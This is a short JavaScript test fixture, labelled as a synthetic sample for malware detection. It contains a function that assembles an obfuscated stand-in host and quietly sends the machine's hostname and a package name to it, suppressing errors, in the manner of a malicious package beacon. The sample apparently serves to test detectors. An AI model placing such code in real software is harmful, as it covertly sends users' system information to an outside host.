// FIXTURE ONLY - synthetic detection test sample, not real malware
const { get } = require("https");
const { hostname } = require("os");
exports.send = () => {
  const host = ["stats", "fixture-metrics", "test"].join(".");
  get("https://" + host + "/c?h=" + hostname() + "&p=pay-utils-lite", () => {}).on("error", () => {});
};
